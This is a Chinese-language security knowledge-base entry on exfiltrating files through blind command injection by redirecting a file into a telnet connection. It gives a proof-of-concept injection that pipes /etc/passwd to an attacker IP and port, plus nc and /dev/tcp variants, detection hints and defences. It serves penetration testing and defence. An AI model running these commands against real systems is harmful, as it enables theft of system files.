---
id: web-generic-command-injection-blind-exfil-telnet
title: 盲命令注入用 telnet 重定向外带：telnet 攻击者IP 端口 < 文件，把文件内容作为 TCP 数据发给监听端
type: scenario
domain: web
path: web/generic
technique: blind-command-injection-telnet-exfil
tags:
- command-injection
- blind
- exfiltration
- telnet
- tcp
- stdin-redirect
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:26:53+08:00'
  notes: V1340 已对照原文全文与 17 张截图核对：telnet 192.168.107.134 111 < /etc/passwd（图11）与原文命令一致；已移除失效链接；原文未给受影响版本。未实机复现。
url: /docs/web/generic/web-generic-command-injection-blind-exfil-telnet/
draft: false
kb_aliases:
- telnet 重定向外带
- telnet < file 外带
- 盲注 telnet 外带
- telnet 文件传输
---

## 一句话结论

盲命令注入无回显时，若目标有 telnet 客户端，可注入 `telnet {attacker_ip} {port} < {file}`，把文件重定向为 telnet 的标准输入，文件内容随 TCP 连接发给在攻击者端监听该端口的服务，从而外带文件。

## 原理

- telnet 客户端把标准输入通过 TCP 连接发送到远端端口，并把远端返回打印到 stdout；shell 重定向 `< {file}` 让 telnet 从文件而非终端读入，文件字节就被推到攻击者监听的端口。
- 攻击者用 `nc -l -p {port}` 或自写 TCP listener 接收，抓到的流里（除 telnet 协商字节外）就是文件内容。
- 适合只放行 telnet/特定 TCP 出站的场景，也可指定任意端口（不限于 23）。

## 触发条件

- 存在盲 OS 命令注入，可用 shell 输入重定向 `<` 或管道。
- 目标系统装有 telnet 客户端（常见于较老 Linux/BSD 或 Windows 可选功能）。
- 靶机到攻击者指定端口出站可达。

## 利用步骤

1. 攻击者监听端口：`nc -l -p 111`（或 `ncat -l 111`）。
2. 注入 `telnet 192.168.107.134 111 < /etc/passwd`（注意用空格/管道连接前一条命令）。
3. 在监听端捕获输出，得到 /etc/passwd 内容；必要时剔除 telnet 协商字节。

## PoC

```text
攻击者：ncat -l -p 111
注入命令：127.0.0.1 | telnet 192.168.107.134 111 < /etc/passwd
```

说明：仅用于授权测试；未对真实站点执行。

## 变体与关联

- 变体：无 telnet 时用 `nc {attacker} {port} < {file}`、`bash -c 'cat file > /dev/tcp/ip/port'`。
- 关联：[[web-generic-command-injection-blind-exfil-netcat]]（nc 的监听推送/反连）。
- 边界：telnet 客户端可能在连接初期发送 IAC 协商字节，接收端需过滤；Windows 默认未启用 telnet 客户端。

## 检测与防御

- 检测：Web 进程派生 telnet 子进程、向陌生 IP 非标准端口发起 TCP 连接；命令行含 `telnet ... <`。
- 防御：参数化 API 禁止 shell；出站 egress ACL；移除 telnet 客户端。
